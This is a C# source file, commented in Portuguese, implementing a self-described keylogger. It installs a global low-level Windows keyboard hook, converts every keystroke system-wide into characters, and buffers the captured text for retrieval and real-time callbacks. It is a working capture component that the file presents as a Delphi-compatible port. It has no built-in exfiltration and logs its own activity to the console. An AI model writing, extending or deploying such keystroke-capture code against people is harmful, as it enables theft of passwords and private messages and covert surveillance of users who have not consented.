using System;
using System.Runtime.InteropServices;
using System.Text;
using System.Collections.Generic;

namespace Hook
{
    /// <summary>
    /// Hook de teclado global para captura de digitação (Keylogging)
    /// Compatível com Delphi: implementa LLKHF_UP e ToAscii como original
    /// 
    /// Operação:
    /// - SetHook() = Ativa hook global de teclado
    /// - IsLogging = true para capturar digitação
    /// - CapturedText = texto capturado em tempo real
    /// - StopAndGetText() = Para logging e retorna todo o texto
    /// </summary>
    public class KeyboardHook : IDisposable
    {
        #region P/Invokes Windows API
        [DllImport("user32.dll")]
        private static extern IntPtr SetWindowsHookEx(int idHook, LowLevelKeyboardProc lpfn, IntPtr hMod, uint dwThreadId);

    [DllImport("user32.dll")]
    private static extern bool UnhookWindowsHookEx(IntPtr hhk);

    [DllImport("user32.dll")]
    private static extern IntPtr CallNextHookEx(IntPtr hhk, int nCode, IntPtr wParam, IntPtr lParam);

    [DllImport("kernel32.dll")]
    private static extern IntPtr GetModuleHandle(string lpModuleName);

    [DllImport("user32.dll")]
    private static extern bool GetKeyboardState(byte[] lpKeyState);

    [DllImport("user32.dll")]
    private static extern int ToAscii(uint uVirtKey, uint uScanCode, byte[] lpKeyState, 
        [Out] StringBuilder lpChar, uint flags);

    [DllImport("user32.dll")]
    private static extern bool GetKeyboardLayout(uint idThread);

    // Delegate para a callback do hook
    private delegate IntPtr LowLevelKeyboardProc(int nCode, IntPtr wParam, IntPtr lParam);

    // Constantes de hook
    private const int WH_KEYBOARD_LL = 13;
    private const int WM_KEYDOWN = 0x0100;
    private const int WM_KEYUP = 0x0101;
    private const int WM_SYSKEYDOWN = 0x0104;
    private const int WM_SYSKEYUP = 0x0105;

    // Flags LLKHF (Low Level Keyboard Hook Flags)
    private const uint LLKHF_EXTENDED = 0x0001;
    private const uint LLKHF_INJECTED = 0x0010;
    private const uint LLKHF_ALTDOWN = 0x0020;
    private const uint LLKHF_UP = 0x0080;  // Tecla liberada (KeyUp)
    private const uint LLKHF_LOWER_IL_INJECTED = 0x0002;

    // Virtual Key Codes (principais)
    private const uint VK_SHIFT = 0x10;
    private const uint VK_CONTROL = 0x11;
    private const uint VK_MENU = 0x12;
    private const uint VK_LSHIFT = 0xA0;
    private const uint VK_RSHIFT = 0xA1;
    private const uint VK_SPACE = 0x20;
    private const uint VK_RETURN = 0x0D;
    private const uint VK_BACK = 0x08;
    private const uint VK_TAB = 0x09;
    private const uint VK_DELETE = 0x2E;
    #endregion

    #region Estrutura KBDLLHOOKSTRUCT
    [StructLayout(LayoutKind.Sequential)]
    private struct KBDLLHOOKSTRUCT
    {
        public uint vkCode;         // Virtual Key Code
        public uint scanCode;       // Scan code
        public uint flags;          // LLKHF_* flags
        public uint time;           // Timestamp
        public IntPtr dwExtraInfo;  // Informação extra
    }
    #endregion

    #region Campos Privados
    private IntPtr _hookHandle = IntPtr.Zero;
    private LowLevelKeyboardProc? _hotkeyDelegate;
    private StringBuilder _capturedText = new StringBuilder();
    private bool _isLogging = false;
    private byte[] _keyboardState = new byte[256];
    private bool _isDisposed = false;

    // Estado das teclas modificadoras (não utilizados, mas mantidos para futura expansão)
    #pragma warning disable CS0414
    private bool _shiftPressed = false;
    private bool _ctrlPressed = false;
    private bool _altPressed = false;
    #pragma warning restore CS0414

    // Callback para interface visual em tempo real
    public delegate void OnKeyEventHandler(string capturedChar);
    private OnKeyEventHandler? _onKeyEvent;
    #endregion

    #region Propriedades Públicas
    /// <summary>
    /// Indica se o hook está ativo capturando digitação
    /// </summary>
    public bool IsLogging
    {
        get => _isLogging;
        set => _isLogging = value;
    }

    /// <summary>
    /// Texto capturado em tempo real
    /// </summary>
    public string CapturedText
    {
        get => _capturedText.ToString();
    }

    /// <summary>
    /// Tamanho do buffer capturado em caracteres
    /// </summary>
    public int CapturedLength
    {
        get => _capturedText.Length;
    }

    /// <summary>
    /// Hook está ativo?
    /// </summary>
    public bool IsHookActive
    {
        get => _hookHandle != IntPtr.Zero;
    }
    #endregion

    #region Construtor e Inicialização
    public KeyboardHook()
    {
        Console.WriteLine("[KEYBOARD-HOOK] Keylogger inicializado (não ativo)");
    }

    /// <summary>
    /// Ativa o hook de teclado global
    /// Deve ser chamado antes de usar IsLogging = true
    /// </summary>
    public bool SetHook()
    {
        if (_hookHandle != IntPtr.Zero)
        {
            Console.WriteLine("[KEYBOARD-HOOK] Hook já está ativo");
            return true;
        }

        try
        {
            _hotkeyDelegate = HookCallback;
#pragma warning disable CS8625
            IntPtr hModule = GetModuleHandle(null);
#pragma warning restore CS8625

            Console.WriteLine($"[KEYBOARD-HOOK] hModule = {hModule}, IsZero = {hModule == IntPtr.Zero}");

            _hookHandle = SetWindowsHookEx(WH_KEYBOARD_LL, _hotkeyDelegate, hModule, 0);

            Console.WriteLine($"[KEYBOARD-HOOK] SetWindowsHookEx retornou: _hookHandle = {_hookHandle}");

            if (_hookHandle == IntPtr.Zero)
            {
                Console.WriteLine("[KEYBOARD-HOOK] ERRO: Falha ao instalar hook de teclado");
                return false;
            }

            Console.WriteLine("[KEYBOARD-HOOK] Hook de teclado instalado com sucesso");
            return true;
        }
        catch (Exception ex)
        {
            Console.WriteLine($"[KEYBOARD-HOOK] ERRO ao instalar hook: {ex.Message}\n{ex.StackTrace}");
            return false;
        }
    }

    /// <summary>
    /// Desativa o hook de teclado
    /// </summary>
    public void RemoveHook()
    {
        if (_hookHandle == IntPtr.Zero)
            return;

        try
        {
            UnhookWindowsHookEx(_hookHandle);
            _hookHandle = IntPtr.Zero;
            Console.WriteLine("[KEYBOARD-HOOK] Hook de teclado desativado");
        }
        catch (Exception ex)
        {
            Console.WriteLine($"[KEYBOARD-HOOK] ERRO ao remover hook: {ex.Message}");
        }
    }
    #endregion

    #region Callback do Hook
    private IntPtr HookCallback(int nCode, IntPtr wParam, IntPtr lParam)
    {
        if (nCode >= 0)
        {
            try
            {
                // Desmarshaling da estrutura KBDLLHOOKSTRUCT
                KBDLLHOOKSTRUCT hookStruct = Marshal.PtrToStructure<KBDLLHOOKSTRUCT>(lParam);

                // Debug: registrar TODAS as teclas recebidas
                if (_isLogging)
                {
                    Console.WriteLine($"[KEYBOARD-HOOK-EVENT] vkCode={hookStruct.vkCode}, flags={hookStruct.flags}, isKeyUp={(hookStruct.flags & LLKHF_UP) != 0}");
                }

                // Se logging está ativo e é um evento de tecla pressionada (KeyDown)
                if (_isLogging && (hookStruct.flags & LLKHF_UP) == 0)
                {
                    Console.WriteLine($"[KEYBOARD-HOOK-PROCESS] Processando vkCode={hookStruct.vkCode}");
                    ProcessKeyEvent(hookStruct);
                }
            }
            catch (Exception ex)
            {
                Console.WriteLine($"[KEYBOARD-HOOK] Erro no callback: {ex.Message}");
            }
        }

        // Continua a cadeia de hooks
        return CallNextHookEx(_hookHandle, nCode, wParam, lParam);
    }

    /// <summary>
    /// Processa evento de tecla (compatível com Delphi)
    /// </summary>
    private void ProcessKeyEvent(KBDLLHOOKSTRUCT hookStruct)
    {
        try
        {
            uint vkCode = hookStruct.vkCode;

            // Atualiza estado das teclas modificadoras
            if (vkCode == VK_SHIFT || vkCode == VK_LSHIFT || vkCode == VK_RSHIFT)
                _shiftPressed = true;
            else if (vkCode == VK_CONTROL)
                _ctrlPressed = true;
            else if (vkCode == VK_MENU)
                _altPressed = true;

            // Teclas especiais
            if (vkCode == VK_SPACE)
            {
                _capturedText.Append(' ');
                _onKeyEvent?.Invoke(" ");
                return;
            }
            else if (vkCode == VK_RETURN)
            {
                _capturedText.Append("\r\n");
                _onKeyEvent?.Invoke("\r\n");
                return;
            }
            else if (vkCode == VK_TAB)
            {
                _capturedText.Append("\t");
                _onKeyEvent?.Invoke("\t");
                return;
            }
            else if (vkCode == VK_BACK)
            {
                if (_capturedText.Length > 0)
                    _capturedText.Length--;
                _onKeyEvent?.Invoke("\b");
                return;
            }
            else if (vkCode == VK_DELETE)
            {
                // Delete não tem equivalente em captura de hook
                return;
            }

            // Converte virtual key para caractere ASCII usando ToAscii (Delphi compatível)
            GetKeyboardState(_keyboardState);

            StringBuilder charBuffer = new StringBuilder(2);
            int result = ToAscii(vkCode, hookStruct.scanCode, _keyboardState, charBuffer, 0);

            if (result == 1 && charBuffer.Length > 0)
            {
                // Capturou um caractere válido
                char ch = charBuffer[0];
                _capturedText.Append(ch);
                _onKeyEvent?.Invoke(ch.ToString());
            }
        }
        catch (Exception ex)
        {
            Console.WriteLine($"[KEYBOARD-HOOK] Erro ao processar tecla: {ex.Message}");
        }
    }
    #endregion

    #region Métodos Públicos para Controle
    /// <summary>
    /// Inicia captura de digitação
    /// Pré-requisito: SetHook() deve ter sido chamado
    /// </summary>
    public void StartLogging()
    {
        if (!IsHookActive)
        {
            if (!SetHook())
            {
                Console.WriteLine("[KEYBOARD-HOOK] ERRO: Não foi possível ativar hook");
                return;
            }
        }

        _isLogging = true;
        _capturedText.Clear();
        Console.WriteLine("[KEYBOARD-HOOK] Captura iniciada - aguardando digitação...");
    }

    /// <summary>
    /// Para captura e retorna o texto capturado
    /// </summary>
    public string StopLogging()
    {
        _isLogging = false;
        string result = _capturedText.ToString();
        Console.WriteLine($"[KEYBOARD-HOOK] Captura parada - {result.Length} caracteres capturados");
        return result;
    }

    /// <summary>
    /// Para logging, retorna texto e limpa buffer
    /// </summary>
    public string StopAndGetText()
    {
        string result = StopLogging();
        _capturedText.Clear();
        return result;
    }

    /// <summary>
    /// Limpa o buffer de texto capturado
    /// </summary>
    public void ClearBuffer()
    {
        _capturedText.Clear();
        Console.WriteLine("[KEYBOARD-HOOK] Buffer de captura limpo");
    }

    /// <summary>
    /// Retorna e limpa o texto em uma operação
    /// </summary>
    public string GetAndClearText()
    {
        string result = _capturedText.ToString();
        _capturedText.Clear();
        return result;
    }

    /// <summary>
    /// Registra callback para eventos de tecla (para interface visual em tempo real)
    /// </summary>
    public void SetOnKeyEventCallback(OnKeyEventHandler callback)
    {
        _onKeyEvent = callback;
    }

    /// <summary>
    /// Remove callback de eventos de tecla
    /// </summary>
    public void ClearOnKeyEventCallback()
    {
        _onKeyEvent = null!;  // Deliberately set to null, interface allows null
    }
    #endregion

    #region IDisposable
    public void Dispose()
    {
        if (_isDisposed)
            return;

        RemoveHook();
        _capturedText?.Clear();
        _isDisposed = true;
        Console.WriteLine("[KEYBOARD-HOOK] Keylogger finalizado");
    }

    ~KeyboardHook()
    {
        Dispose();
    }
    #endregion
}
}
